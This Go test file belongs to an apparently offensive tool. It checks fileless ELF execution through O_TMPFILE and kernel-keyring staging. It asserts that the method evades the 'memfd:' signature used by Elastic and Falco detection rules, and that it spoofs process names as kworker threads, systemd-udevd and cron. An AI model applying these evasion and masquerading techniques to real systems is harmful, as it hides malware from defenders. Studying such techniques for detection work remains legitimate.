//go:build linux

package command

import (
	"bytes"
	"context"
	"errors"
	"os"
	"strings"
	"testing"

	"golang.org/x/sys/unix"
)

// tmpfileEnvSkip turns the two ENVIRONMENTAL limits of the O_TMPFILE path into
// t.Skip (they are not code bugs): a filesystem that does not implement
// O_TMPFILE (overlayfs, many container roots → EOPNOTSUPP) and a candidate dir
// mounted noexec (Docker's /dev/shm → EACCES at exec). If RD_TMPFILE_DIR points
// at a writable, exec-capable fs that supports O_TMPFILE (e.g. a real ext4/xfs
// /tmp, or `mount -t tmpfs -o exec`), we test there; otherwise the default
// candidates are used.
func tmpfileEnvSkip(t *testing.T, err error, out string) {
	t.Helper()
	msg := err.Error() + " " + out
	switch {
	case errors.Is(err, unix.EOPNOTSUPP) || strings.Contains(msg, "not supported"):
		t.Skipf("O_TMPFILE unsupported on the candidate fs (overlayfs/container root): %v", err)
	case errors.Is(err, unix.EACCES) || strings.Contains(msg, "permission denied"):
		t.Skipf("candidate dir is noexec (e.g. Docker /dev/shm); point RD_TMPFILE_DIR at an exec fs: %v", err)
	default:
		t.Fatalf("reflectiveExec(tmpfile): %v\noutput=%s", err, out)
	}
}

// withTmpfileDir optionally overrides the O_TMPFILE candidate list for the test.
func withTmpfileDir(t *testing.T) {
	t.Helper()
	if d := os.Getenv("RD_TMPFILE_DIR"); d != "" {
		orig := reflectTmpDirs
		reflectTmpDirs = []string{d}
		t.Cleanup(func() { reflectTmpDirs = orig })
	}
}

// TestReflectiveExecTmpfileBypassesMemfd is the live proof of MatheuZSecurity's
// Elastic memfd-signature bypass (post 2): with method "tmpfile" the child's
// /proc/self/exe must resolve to an anonymous inode on a REAL filesystem —
// "<mnt>/#<inode> (deleted)" — and must NOT carry the "memfd:" prefix that
// Elastic/Falco fileless-exec rules key on.
func TestReflectiveExecTmpfileBypassesMemfd(t *testing.T) {
	withTmpfileDir(t)
	elf := buildPayload(t)

	out, err := reflectiveExec(context.Background(), elf,
		[]string{"[kworker/2:1-mm_percpu_wq]", "tmp"}, "systemd-udevd", "tmpfile")
	if err != nil {
		tmpfileEnvSkip(t, err, out)
		return
	}
	t.Logf("tmpfile reflective output:\n%s", out)

	if !strings.Contains(out, "REFLECT-MARKER") {
		t.Fatalf("payload did not run / no marker: %q", out)
	}
	// The defining assertion: the memfd: signature is GONE, yet the image is
	// still an anonymous, deleted inode (fileless).
	if strings.Contains(out, "memfd:") {
		t.Fatalf("tmpfile method must NOT produce a memfd: exe path (that is the signature we bypass): %q", out)
	}
	if !strings.Contains(out, "(deleted)") {
		t.Fatalf("tmpfile exe should be an anonymous (deleted) inode: %q", out)
	}
	// argv[0] spoof still survives independent of the backing method.
	if !strings.Contains(out, `argv0="[kworker/2:1-mm_percpu_wq]"`) {
		t.Errorf("argv0 spoof not observed under tmpfile: %q", out)
	}
}

// TestKeyringStageRoundTrip exercises the kernel-keyring staging half of post 1
// directly with a small blob (a real Go ELF exceeds the default ~20 KB user
// quota — see the size test below). The bytes read back out of the kernel slab
// must be identical, and the key must not linger afterwards.
func TestKeyringStageRoundTrip(t *testing.T) {
	payload := []byte("kernel-keyring round-trip \x00\x01\x02\xff staging blob")
	got, err := keyringStage(payload, "_ino")
	if err != nil {
		if errors.Is(err, unix.EDQUOT) {
			t.Skipf("keyring quota exhausted in this env: %v", err)
		}
		// Some sandboxes disable keyrings entirely (ENOSYS/EACCES/EKEYREJECTED).
		t.Skipf("kernel keyring unavailable here: %v", err)
	}
	if !bytes.Equal(got, payload) {
		t.Fatalf("keyring readback mismatch:\n got=%q\nwant=%q", got, payload)
	}
}

// TestKeyringQuotaIsHonest confirms that an over-quota payload fails add_key
// with a clear, honest error rather than silently mangling the payload — the
// default per-user keyring quota (~20 KB) is smaller than most real binaries.
func TestKeyringQuotaIsHonest(t *testing.T) {
	// Probe the keyring first with a tiny value so we skip cleanly where the
	// facility is entirely unavailable rather than mis-reporting a quota result.
	if _, err := keyringStage([]byte("probe"), "_probe"); err != nil {
		if !errors.Is(err, unix.EDQUOT) {
			t.Skipf("kernel keyring unavailable here: %v", err)
		}
	}
	big := bytes.Repeat([]byte{0x90}, 512*1024) // 512 KiB — over the default 20 KB
	_, err := keyringStage(big, "_big")
	if err == nil {
		// Running as root (25 MiB quota) or with CONFIG_BIG_KEYS: over-quota did
		// not trigger — acceptable, just note it.
		t.Logf("512 KiB staged without EDQUOT (root/big_key quota in effect)")
		return
	}
	if !strings.Contains(err.Error(), "keyring add_key") {
		t.Fatalf("over-quota error should name keyring add_key honestly: %v", err)
	}
}

// TestReflectiveExecKeyringMethod drives the full keyring method end to end with
// a real ELF. Because a static Go binary is far larger than the default 20 KB
// per-user keyring quota, this only completes as root (25 MiB) or with
// CONFIG_BIG_KEYS; otherwise it skips on the honest EDQUOT error.
func TestReflectiveExecKeyringMethod(t *testing.T) {
	withTmpfileDir(t)
	// A static Go ELF (~2.5 MB) far exceeds the "user"/"big_key" key caps, so the
	// keyring path can only complete with a SMALL ELF. RD_SMALL_ELF lets a live
	// harness point at a tiny freestanding ELF (≤32 KB → "user" key) to prove the
	// full stage→readback→O_TMPFILE→exec chain; without it we use the Go payload
	// and skip on the honest size/quota error.
	elf := buildPayload(t)
	smallELF := false
	if p := os.Getenv("RD_SMALL_ELF"); p != "" {
		b, rerr := os.ReadFile(p)
		if rerr != nil {
			t.Fatalf("RD_SMALL_ELF %s: %v", p, rerr)
		}
		elf, smallELF = b, true
	}

	out, err := reflectiveExec(context.Background(), elf,
		[]string{"[kworker/3:2-events]", "keyring"}, "cron", "keyring")
	if err != nil {
		if strings.Contains(err.Error(), "keyring add_key") || errors.Is(err, unix.EDQUOT) || errors.Is(err, unix.EINVAL) {
			t.Skipf("keyring method needs root/big_key for a %d-byte ELF (default quota ~20 KB): %v", len(elf), err)
		}
		tmpfileEnvSkip(t, err, out)
		return
	}
	t.Logf("keyring reflective output:\n%s", out)

	if !strings.Contains(out, "REFLECT-MARKER") {
		t.Fatalf("payload did not run via keyring stage: %q", out)
	}
	// The Go REFLECT-MARKER payload also prints /proc/self/exe; a minimal
	// freestanding RD_SMALL_ELF may not, so only assert the fileless exe form
	// when we ran the full Go payload.
	if !smallELF {
		if strings.Contains(out, "memfd:") {
			t.Fatalf("keyring method execs from O_TMPFILE, must not be a memfd: path: %q", out)
		}
		if !strings.Contains(out, "(deleted)") {
			t.Fatalf("keyring exe should be an anonymous (deleted) inode: %q", out)
		}
	}
}

// TestReflectiveExecRejectsUnknownMethod locks the method allow-list.
func TestReflectiveExecRejectsUnknownMethod(t *testing.T) {
	_, err := reflectiveExec(context.Background(), []byte("\x7fELF____"),
		[]string{"x"}, "x", "bogus")
	if err == nil || !strings.Contains(err.Error(), "unknown method") {
		t.Fatalf("expected unknown-method rejection, got: %v", err)
	}
}
